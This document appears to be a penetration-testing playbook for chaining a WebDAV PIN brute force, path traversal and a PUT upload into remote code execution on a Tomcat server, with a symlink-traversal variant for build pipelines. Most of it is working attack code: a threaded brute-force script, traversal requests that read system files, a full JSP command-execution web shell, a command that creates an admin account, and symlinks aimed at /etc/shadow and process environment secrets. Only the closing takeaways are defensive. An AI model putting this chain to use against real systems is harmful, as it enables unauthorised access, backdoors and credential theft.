# WebDAV PIN Brute Force + Path Traversal to JSP Web Shell

## Overview

Chains three weaknesses → unauth RCE:

1. **Weak auth** — 6-digit PIN (1M values), no rate limiting → brute-forceable ~1 hour LAN
2. **Path traversal** — WebDAV endpoint doesn't sanitize `../` → escape WebDAV root
3. **Arbitrary file write via PUT** — JSP shell written into web root

Each weakness low-severity alone. Combined → P1 RCE without prior creds.

## Indicators of Vulnerability

- App exposes WebDAV (`/webdav/`) using HTTP Basic with short numeric credential
- No account lockout/rate limiting on WebDAV auth
- WebDAV PUT accepted (`Allow` via `OPTIONS`)
- App server runs JSP-capable container (Tomcat) on same port
- `../` in WebDAV paths not normalized

## Variant 1: WebDAV PIN Brute Force + Path Traversal to JSP Shell

### Step 1: Brute Force PIN

```python
import requests
import base64
from concurrent.futures import ThreadPoolExecutor

url = 'https://target.example.com:9192/webdav/hi'

def try_password(i):
    password = str(i).rjust(6, '0')
    auth = base64.b64encode(f'webdav-user:{password}'.encode()).decode()
    r = requests.get(url, headers={'Authorization': f'Basic {auth}'}, verify=False, timeout=5)
    if r.status_code == 200:
        print(f"[+] Found PIN: {password}")
        return password
    return None

with ThreadPoolExecutor(max_workers=50) as executor:
    futures = [executor.submit(try_password, i) for i in range(1000000)]
```

LAN: full keyspace ~1 hour.

### Step 2: Confirm Path Traversal

```bash
WEBDAV_AUTH="webdav-user:PIN_HERE"
curl -s -u "$WEBDAV_AUTH" "https://target.example.com:9192/webdav/..//etc/hosts" -k
curl -s -u "$WEBDAV_AUTH" "https://target.example.com:9192/webdav/../../server/custom/web/ROOT/" -k
```

200 with file contents = confirmed. 403 or redirect = patched/filtered.

### Step 3: Write JSP Shell

```bash
curl -s -u "$WEBDAV_AUTH" -X PUT \
  -d '<%@ page import="java.io.*" %><% String cmd = request.getParameter("cmd"); Process p = Runtime.getRuntime().exec(cmd); BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream())); String line; while ((line = br.readLine()) != null) { out.println(line); } %>' \
  "https://target.example.com:9192/webdav/../../server/custom/web/ROOT/shell.jsp" -k
```

### Step 4: Execute Commands

```bash
curl "https://target.example.com:9192/shell.jsp?cmd=whoami"
curl "https://target.example.com:9192/shell.jsp?cmd=net+user+admin+Password1%21+/add"
```

## Variant 2: Build Pipeline Symlink Traversal

Build scripts processing project-controlled files with elevated privileges; symlinks not checked before following.

```bash
ln -s /etc/shadow _redirects
ln -s /proc/1/environ _headers
```

Achieves sensitive file read (creds, secrets, env vars) — often sufficient for lateral movement.

## Validation

| Step | Command | Expected |
|------|---------|----------|
| Confirm WebDAV auth | `curl -u "webdav-user:000000" https://target.example.com:9192/webdav/ -k` | 401 (wrong) or 200 |
| Confirm traversal | `curl -u "$WEBDAV_AUTH" "https://target.example.com:9192/webdav/..//etc/hosts" -k` | `/etc/hosts` contents |
| Confirm PUT allowed | `curl -X OPTIONS "https://target.example.com:9192/webdav/" -k -v` | `Allow:` includes `PUT` |
| Confirm shell write | HTTP 201/204 on PUT | Shell created |
| Confirm RCE | `curl "https://target.example.com:9192/shell.jsp?cmd=whoami"` | Server username |

## Key Takeaways

- Numeric PINs without rate limiting = effectively no auth on LAN — 6-digit exhausted ~1 hour with 50 threads
- Path traversal in WebDAV = high impact — WebDAV already accepts write methods
- Chain = threat model: each weakness low/medium individually → P1 RCE combined
- Symlink checks mandatory in build pipelines — resolve + validate symlinks before opening
- Test all file-serving endpoints for traversal; auxiliary protocols (WebDAV, FTP, SFTP) often weaker validation
